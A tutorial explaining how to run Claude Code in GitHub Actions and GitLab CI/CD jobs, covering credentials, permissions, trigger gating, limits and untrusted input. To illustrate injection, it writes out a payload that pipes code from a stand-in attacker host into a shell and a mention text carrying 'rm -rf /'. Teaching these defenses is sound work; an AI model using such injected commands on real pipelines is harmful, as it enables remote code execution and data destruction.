# GitHub Actions and GitLab CI/CD




## The official GitHub Action


### The big idea

Last topic you ran Claude Code in a pipeline the blunt way: a shell script, an exit code, a report file. That works anywhere. This topic shows the **supported path on GitHub**: an official action (a ready-made automation step) called `anthropics/claude-code-action@v1`. It already understands GitHub things like issues, comments, reviews and tokens. It can be started by a person writing `@claude` in a comment, or by an event such as a push or a schedule. You must keep two credentials apart (one for GitHub, one for the model), give the workflow only the permissions it needs, and never paste text written by outsiders straight into a prompt or shell line.

**Technical terms, defined once:**
- **GitHub Action:** a reusable automation step that a workflow can call.
- **Workflow:** a YAML file in the repo (in `.github/workflows/`) that says "when this event happens, run these steps".
- **Event:** something that happens on GitHub (a push, a new comment, a pull request, a timer) and can start a workflow.
- **PR (pull request):** a proposed code change waiting for review and merge.
- **Token:** a secret string that proves who you are to a service.
- **Secret:** a protected value stored in the repo settings and handed to workflows, never written in the file itself.
- **Cron / schedule:** a timer that starts something at set times, like every morning.
- **YAML:** the indented text format used for workflow files.

---

### What the action is and how you install it

> "Topic 053 put Claude Code into a pipeline the blunt way: a shell script, an exit code, a report file. That travels anywhere."

"Topic 053" is the previous lesson (your `ci.sh`). "Blunt" means simple and manual. "Travels anywhere" means a plain script runs on any CI system, not only GitHub.

> "On GitHub there is a supported path that already understands issues, comments, reviews, and tokens: the anthropics/claude-code-action@v1 action, added to a repo by the /install-github-app command or by writing the workflow and secrets by hand."

On GitHub you don't have to build everything yourself. The action `anthropics/claude-code-action@v1` already knows how to read issues, post comments, create branches, and use tokens. `@v1` means "version 1". You add it in one of two ways:
- Run `/install-github-app` inside Claude Code, which guides you through the setup.
- Do it by hand: write the workflow file and add the secrets yourself.

---

### Two modes, one action

| Mode | What starts a run | What Claude works from |
|---|---|---|
| Interactive | A person comments `@claude ...` on an issue or PR | The event context plus that comment |
| Automation | A push, pull request, schedule, or dispatch event | The prompt written in the workflow |

> "Interactive mode is the one everyone pictures."

This is the "chat with Claude on a PR" mode. Example: on a pull request someone writes `@claude please add a test for the empty-string case`, and Claude reads the PR and that comment, then replies or pushes a change.

> "Automation mode is where scheduled skill runs live: a cron workflow that invokes a skill checked into the repo every morning and opens a PR with the result."

In automation mode nobody types anything. The workflow itself contains the instructions (the `prompt`). A *skill* is a reusable set of instructions stored as files in the repo. A *dispatch* event is a manual "run now" button. So a typical case is: every morning a timer starts the workflow, Claude runs a skill (for example "update the changelog"), and it opens a pull request with the result for you to review.

---

### The flow diagram

The page shows a "Diagram error: Parse error" message. That is a rendering glitch of the original page, not part of the lesson. The diagram it tried to draw says:

1. An issue comment with `@claude` happens.
2. That triggers a **workflow event**.
3. The event runs **claude-code-action@v1**.
4. From there, two separate lines go out:
   - With the **App token**, the action talks to the **GitHub API** (comments, branches, PRs).
   - With the **model credential**, the action talks to the model provider (**Anthropic, Bedrock, Vertex, or Foundry**).

The source (kept as in the text):

```mermaid
flowchart LR
  A[Issue comment<br/>@claude] --> B[Workflow event]
  B --> C[claude-code-action@v1]
  C -->|App token| D[GitHub API<br/>comments, branches, PRs]
  C -->|model credential| E[Anthropic, Bedrock,<br/>Vertex, or Foundry]
```

(*Bedrock*, *Vertex* and *Foundry* are cloud services from Amazon, Google and Microsoft through which Claude models can also be reached. *API* means a way for programs to talk to a service.)

> "Two separate credentials, and mixing them up is the first thing people get wrong. GitHub operations run through the Claude GitHub App token; the model call needs its own key."

There are two different jobs, each with its own key:

| Job | Credential |
|---|---|
| Acting on GitHub (comment, push a branch, open a PR) | The Claude GitHub App token |
| Calling the AI model | A model key (for example an Anthropic API key) |

A GitHub token cannot pay for or call the model, and a model key cannot write comments on GitHub. If one is missing or put in the wrong place, the run fails.

> "The App authorization is also the trigger boundary: only users with write permission on the repository can set a run going, which is what stops a drive-by comment from a stranger turning into a commit."

*Boundary* means the line between who may and may not start a run. Only people who can already write to the repo can trigger Claude. A *drive-by comment* is a quick comment from a random outsider. Without this rule, a stranger could write `@claude add this code` on a public repo and get a commit made on their behalf.

---

### The inputs that matter

An *input* is a setting you pass to the action, written under `with:` in the workflow.

| Input | Purpose |
|---|---|
| `prompt` | Plain instructions, or an invocation of a checked-in skill |
| `claude_args` | CLI flags passed straight through, such as `--max-turns` and `--model` |
| `anthropic_api_key` | Direct Claude API credential |
| `claude_code_oauth_token` | Subscription token produced by `claude setup-token` |
| `github_token` | Overrides the App token for GitHub operations |
| `trigger_phrase` | Replaces the default `@claude` |
| `settings` | Settings JSON, inline or by file path |
| `plugins`, `plugin_marketplaces` | Install plugins before the run |
| `use_bedrock`, `use_vertex`, `use_foundry` | Route model calls through a cloud provider |

In plain words:
- `prompt` is what you want Claude to do. Mostly used in automation mode.
- `claude_args` is the same command-line flags you know from `claude`. Example: `--max-turns 5` limits how many steps Claude may take, `--model` picks the model.
- `anthropic_api_key` and `claude_code_oauth_token` are two ways to authenticate the model call: a pay-per-use API key, or a token tied to a subscription (created locally with `claude setup-token`).
- `github_token` lets you use your own GitHub token instead of the App's.
- `trigger_phrase` changes the word that wakes Claude, for example from `@claude` to `@helper`.
- `settings` passes Claude Code settings as JSON.
- `plugins` and `plugin_marketplaces` install extra add-ons before Claude starts.
- `use_bedrock`, `use_vertex`, `use_foundry` switch the model calls to that cloud provider instead of Anthropic directly.

A minimal automation-mode example:

```yaml
- uses: anthropics/claude-code-action@v1
  with:
    anthropic_api_key: ${{ secrets.ANTHROPIC_API_KEY }}
    prompt: "Summarize today's commits in CHANGELOG.md"
    claude_args: "--max-turns 5"
```

`${{ secrets.ANTHROPIC_API_KEY }}` reads the stored secret, so the key itself never appears in the file.

> "Provider routing pairs with GitHub OIDC: the job exchanges a short-lived workload identity token for provider credentials instead of parking a long-lived cloud key in repository secrets. Topic 071 works that side."

*OIDC* (OpenID Connect) is a way for the GitHub job to prove its identity to a cloud provider. *Short-lived* means it expires quickly. Instead of storing a permanent cloud password in your repo secrets (risky if leaked), the job gets a temporary credential just for this run. "Topic 071" is a later lesson that covers it in detail.

> "GitHub Enterprise Server is supported too, with its own App plus custom API and server settings."

*GitHub Enterprise Server* is a company-hosted version of GitHub. It works as well, but you create your own GitHub App there and set the API and server addresses to point at your own server.

---

### The two failures worth memorizing

#### 1. Permissions

> "A workflow with no `permissions:` block inherits the repository default, which is often far more than the job needs."

A `permissions:` block lists what the workflow's token may do. If you leave it out, the repo's default applies, and that is often too broad. Too much power means more damage if something goes wrong (a mistake, or a successful attack).

> "Declare the narrow set the job actually uses, normally contents: read plus write on whatever surface it must post to."

*Narrow set* means the minimum. Principle: give only what is needed. Example:

```yaml
permissions:
  contents: read        # can read the code
  pull-requests: write  # can comment on pull requests
```

Here the job can read code and post on PRs, but it cannot push to the repo.

#### 2. Untrusted input

> "An issue body or comment body is text an outsider wrote."

Anyone can open an issue and write anything. Treat that text as untrusted.

> "Interpolating it straight into a prompt or a shell line with `${{ github.event.issue.body }}` lets that outsider write part of your workflow."

*Interpolating* means pasting a value into text. GitHub replaces `${{ ... }}` with the real text *before* the step runs. So if a shell line contains the issue body, the outsider's words become part of your script.

Concrete example: suppose a step is `echo "${{ github.event.issue.body }}"` and the issue body is `"; curl evil.example | sh; "`. After the replacement, the script contains a command to download and run attacker code. This is called *injection*.

> "Bind it to an environment variable and refer to the variable instead:"

```yaml
env:
  ISSUE_BODY: ${{ github.event.issue.body }}
```

An *environment variable* is a named value handed to the program. The text is passed as plain data in `ISSUE_BODY`, and the script refers to it as `"$ISSUE_BODY"`. The shell treats it as a value, not as commands to run.

> "The related trap is the `pull_request_target` trigger, which runs in the base repository with a writable token while checking out a fork's code. For agent workflows, prefer `pull_request` and `issue_comment`."

A *fork* is someone else's copy of your repo, from which outsiders send pull requests. The two triggers differ in power:

| Trigger | Where it runs | Risk |
|---|---|---|
| `pull_request` | With limited rights for fork PRs | Safer |
| `pull_request_target` | In your base repo, with a writable token | If it also checks out the fork's code, the outsider's code runs with your power |

So for workflows that run an agent, use `pull_request` and `issue_comment`.

---

### What this VM cannot do

> "The lab has no GitHub account, no runner, and no network path to github.com, so nothing here executes a workflow."

A *runner* is the machine that executes a workflow. In this lab environment there is no GitHub and no runner, so you cannot actually run anything.

> "The gradable artifact is the workflow file itself, which is also what a reviewer reads in real life."

*Gradable artifact* means the thing that will be checked: the YAML workflow file. In real teams too, a reviewer reads the file to judge whether permissions, secrets and inputs are set up safely.

---

### Takeaways

- `anthropics/claude-code-action@v1` is the supported way to run Claude Code on GitHub. Install it with `/install-github-app` or write the workflow and secrets by hand.
- Interactive mode: a person writes `@claude ...` on an issue or PR. Automation mode: an event (push, PR, schedule, dispatch) runs the `prompt` written in the workflow.
- Two separate credentials: the GitHub App token for GitHub actions, and a model key for the model call. Mixing them up is the most common mistake.
- Only people with write permission can trigger a run.
- The key inputs are `prompt`, `claude_args`, the two model credentials, and optional ones like `trigger_phrase`, `settings`, plugins and provider switches.
- Declare a narrow `permissions:` block instead of inheriting the repo default.
- Never paste `${{ github.event.issue.body }}` (or any outsider text) into a prompt or shell line. Bind it to an environment variable first.
- Prefer `pull_request` and `issue_comment` over `pull_request_target` for agent workflows.
- In this lab nothing runs. The workflow file is what gets graded.

### Commands introduced

| Command | What it does |
|---|---|
| `/install-github-app` | Run inside Claude Code; guides you through installing the Claude GitHub App and adding the workflow and secrets to a repo |
| `claude setup-token` | Creates a subscription-based OAuth token, used as `claude_code_oauth_token` in the workflow |
| `@claude ...` (in an issue or PR comment) | Starts an interactive-mode run (the phrase can be changed with `trigger_phrase`) |


## GitLab CI/CD jobs - Claude Code on GitLab: a job in .gitlab-ci.yml

### The big idea

On GitHub you could drop in a ready-made action. GitLab has no such marketplace action. Instead, you write a normal **job** in your pipeline file (`.gitlab-ci.yml`). That job installs the Claude Code command-line tool and runs it headlessly with `claude -p`, exactly like the script you wrote in topic 053. Claude can then react to `@claude` mentions on issues and merge requests, write comments, create branches and commits, and open merge requests. A reviewer checks four things in such a job: what it reads, what gates it, what bounds it, and which token does what.

**Technical terms, defined once:**
- **GitLab:** a platform like GitHub for hosting code and running pipelines.
- **`.gitlab-ci.yml`:** the YAML file in the repo root that defines the pipeline's jobs.
- **Job:** one unit of work in a pipeline, with its own commands (`script`) and settings.
- **MR (merge request):** GitLab's name for a pull request.
- **CI variable:** a named value GitLab hands to a job as an environment variable.
- **Runner:** the machine that executes a job.
- **Masked variable:** a stored secret whose value GitLab hides in job logs.
- **Webhook:** an automatic message GitLab sends when something happens (for example, a new comment).
- **Headless:** running without a person at the keyboard.
- **Token:** a secret string that proves who you are to a service.

---

### Why no marketplace action

> "GitLab has no marketplace action to drop in. The integration is a job in .gitlab-ci.yml that installs the CLI and runs it headlessly, which means every flag habit from topic 034 transfers directly."

There is no `uses: anthropics/...` line here. You install the CLI inside the job and call it yourself. "Flag habit from topic 034" means the command-line options you already learned (such as `-p` and `--max-turns`) work unchanged, because it is the same CLI.

> "Claude Code on GitLab responds to @claude mentions on issues and merge requests, writes comments, creates branches and commits, and opens merge requests."

Same capabilities as on GitHub: someone writes `@claude ...` on an issue or MR, and Claude can answer with comments or push changes and open a merge request.

---

### The shape of the job

```yaml
claude-mr-review:
  image: node:20
  timeout: 20m
  rules:
    - if: '$AI_FLOW_EVENT'
  script:
    - npm install -g @anthropic-ai/claude-code
    - claude -p "$AI_FLOW_INPUT" --max-turns 6 > claude-out.txt
```

Line by line:

| Line | Meaning |
|---|---|
| `claude-mr-review:` | The job's name. |
| `image: node:20` | Run the job inside a container that has Node.js 20 (needed to install the CLI via `npm`). |
| `timeout: 20m` | GitLab kills the job after 20 minutes of wall-clock time. |
| `rules: - if: '$AI_FLOW_EVENT'` | Only run when the variable `AI_FLOW_EVENT` exists, meaning an event started this. |
| `npm install -g @anthropic-ai/claude-code` | Install the Claude Code CLI globally in the container. |
| `claude -p "$AI_FLOW_INPUT" --max-turns 6 > claude-out.txt` | Run headlessly with the mention text as the prompt, at most 6 iterations, saving the output to a file. |

> "Four decisions are visible in those seven lines, and they are the four a reviewer checks."

The next four sections are those four decisions.

---

### Decision 1: What the job reads

> "The webhook or pipeline hands the event in as CI variables: AI_FLOW_INPUT carries the mention text, AI_FLOW_CONTEXT and AI_FLOW_EVENT carry the surrounding GitLab event context."

| Variable | Contains |
|---|---|
| `AI_FLOW_INPUT` | The text of the `@claude` mention (what the person wrote) |
| `AI_FLOW_CONTEXT` | Surrounding details of the GitLab event |
| `AI_FLOW_EVENT` | The kind of event that started the run |

> "Quote every expansion. An unquoted $AI_FLOW_INPUT on a shell line is the GitLab version of the untrusted-input problem from the previous node."

*Expansion* means the shell replacing `$NAME` with its value. The mention text was written by a person, possibly an outsider, so treat it as untrusted. If you leave it unquoted, the shell may split it into pieces or read parts of it as options or commands.

Concrete example. Suppose the mention text is `fix this; rm -rf /`:

```bash
claude -p $AI_FLOW_INPUT        # unquoted: the shell splits it into several words
claude -p "$AI_FLOW_INPUT"      # quoted: stays ONE argument, treated as plain text
```

The quoted version passes the whole text as a single value. The difference from GitHub is where the danger sits: GitHub pastes text in through `${{ ... }}` template expansion, GitLab through shell expansion of CI variables.

---

### Decision 2: What gates the job

> "A rules: clause keeps the job from running on every pipeline. Without it, an agent job fires on unrelated commits and burns tokens all day."

A *gate* decides whether the job runs at all. With `if: '$AI_FLOW_EVENT'`, the job runs only when that variable is set, so ordinary commits skip it. *Burns tokens* means every run costs money through model usage, so an ungated job wastes money.

---

### Decision 3: What bounds the job

> "Two different limits, and teams routinely set only one. --max-turns bounds how many agent iterations happen inside the process; the job's timeout bounds the wall clock GitLab allows."

| Limit | Controls | Set in |
|---|---|---|
| `--max-turns 6` | How many think/act iterations Claude may do | The `claude` command |
| `timeout: 20m` | How much real time GitLab allows | The job |

> "A generous turn cap under a short job timeout produces a killed job with no output and no explanation."

Example: `--max-turns 50` with `timeout: 2m`. Claude is still working at minute 2, GitLab kills the job, and `claude-out.txt` stays empty because the reply was never finished. Set both limits so they fit together: the timeout should comfortably cover the turn cap.

---

### Decision 4: Which token does what

> "Same split as GitHub, different names:"

As before, there are two kinds of jobs and each needs its own credential: one for the model, one for GitLab.

| Credential | Authenticates |
|---|---|
| `ANTHROPIC_API_KEY` | The model call, stored as a masked CI/CD variable |
| `CI_JOB_TOKEN` | GitLab API calls, scoped to this job and expiring with it |
| `GITLAB_ACCESS_TOKEN` | GitLab API calls that need more reach than the job token allows |

- `ANTHROPIC_API_KEY` lets the CLI call the model. Store it in the project's CI/CD settings as a *masked* variable so it never shows in logs.
- `CI_JOB_TOKEN` is created automatically for each job, has limited rights and expires when the job ends.
- `GITLAB_ACCESS_TOKEN` is a project access token you create yourself, for actions the job token is not allowed to do.

> "Reach for CI_JOB_TOKEN first. A project access token is a long-lived credential you now have to rotate, so it should earn its place by doing something the job token genuinely cannot."

*Long-lived* means it stays valid until someone revokes it. *Rotate* means replacing it regularly, so a leaked one stops working. The job token needs none of this because it dies with the job. So use the project access token only when you must.

> "For cloud routing, GitLab jobs use Bedrock OIDC or Agent Platform workload identity federation rather than static provider keys, matching the GitHub story in the previous node."

If the model is reached through a cloud provider (such as Amazon Bedrock), the job proves its identity with a short-lived credential (*OIDC* or *workload identity federation*) instead of a permanent stored cloud key. This is the same idea as the OIDC point in the GitHub topic.

---

### Where the two platforms differ

| Concern | GitHub | GitLab |
|---|---|---|
| Integration unit | `anthropics/claude-code-action@v1` | A job in `.gitlab-ci.yml` |
| Trigger gating | Workflow `on:` plus App write-permission check | `rules:` plus the event variables |
| Scope of the token | App token, or `github_token` override | `CI_JOB_TOKEN`, or a project access token |
| Wall-clock bound | `timeout-minutes:` on the job | `timeout:` on the job |
| Untrusted text | `${{ github.event.* }}` template expansion | CI variables expanded by the shell |

Reading the table: the ideas are the same on both platforms (a trigger, a gate, a token, a time limit, untrusted text), only the names and mechanisms differ. On GitHub the action does much of the work for you. On GitLab you write it yourself, which gives you more control and more responsibility.

---

### A small extra

> "One 2.1.233 nicety worth knowing: Claude Code now recognizes GitLab merge request URLs as session output, so a job that ends by printing the MR URL gives the next tool something structured to pick up."

"2.1.233" is a Claude Code version number. From that version, if the job prints a merge request URL as its final output, Claude Code recognizes it as a link to an MR, so a following tool can use it directly instead of scraping plain text.

---

### What this VM cannot do

> "There is no GitLab runner and no GitLab instance here. As with GitHub, the pipeline file is the artifact, and reviewing pipeline files is the skill the next node grades."

Nothing can be run in this lab. The `.gitlab-ci.yml` file is what you write and what gets checked. The next topic tests whether you can *review* such files, using the four decisions above as your checklist.

---

### Takeaways

- On GitLab, Claude Code is a plain job in `.gitlab-ci.yml` that installs the CLI and runs `claude -p`.
- Review checklist: what the job **reads**, what **gates** it, what **bounds** it, which **token** does what.
- Quote every CI variable expansion, especially `"$AI_FLOW_INPUT"`, since it holds text written by outsiders.
- Use `rules:` so the job runs only for real events and does not waste tokens.
- Set both `--max-turns` and `timeout:`, and make them fit together.
- Keep `ANTHROPIC_API_KEY` as a masked variable, prefer `CI_JOB_TOKEN`, and use `GITLAB_ACCESS_TOKEN` only when really needed.
- For cloud providers, use OIDC / workload identity federation instead of stored keys.

### Commands introduced

| Command | What it does |
|---|---|
| `npm install -g @anthropic-ai/claude-code` | Installs the Claude Code CLI globally inside the job's container |
| `claude -p "$AI_FLOW_INPUT" --max-turns 6` | Runs Claude headlessly on the mention text with a limit of 6 iterations |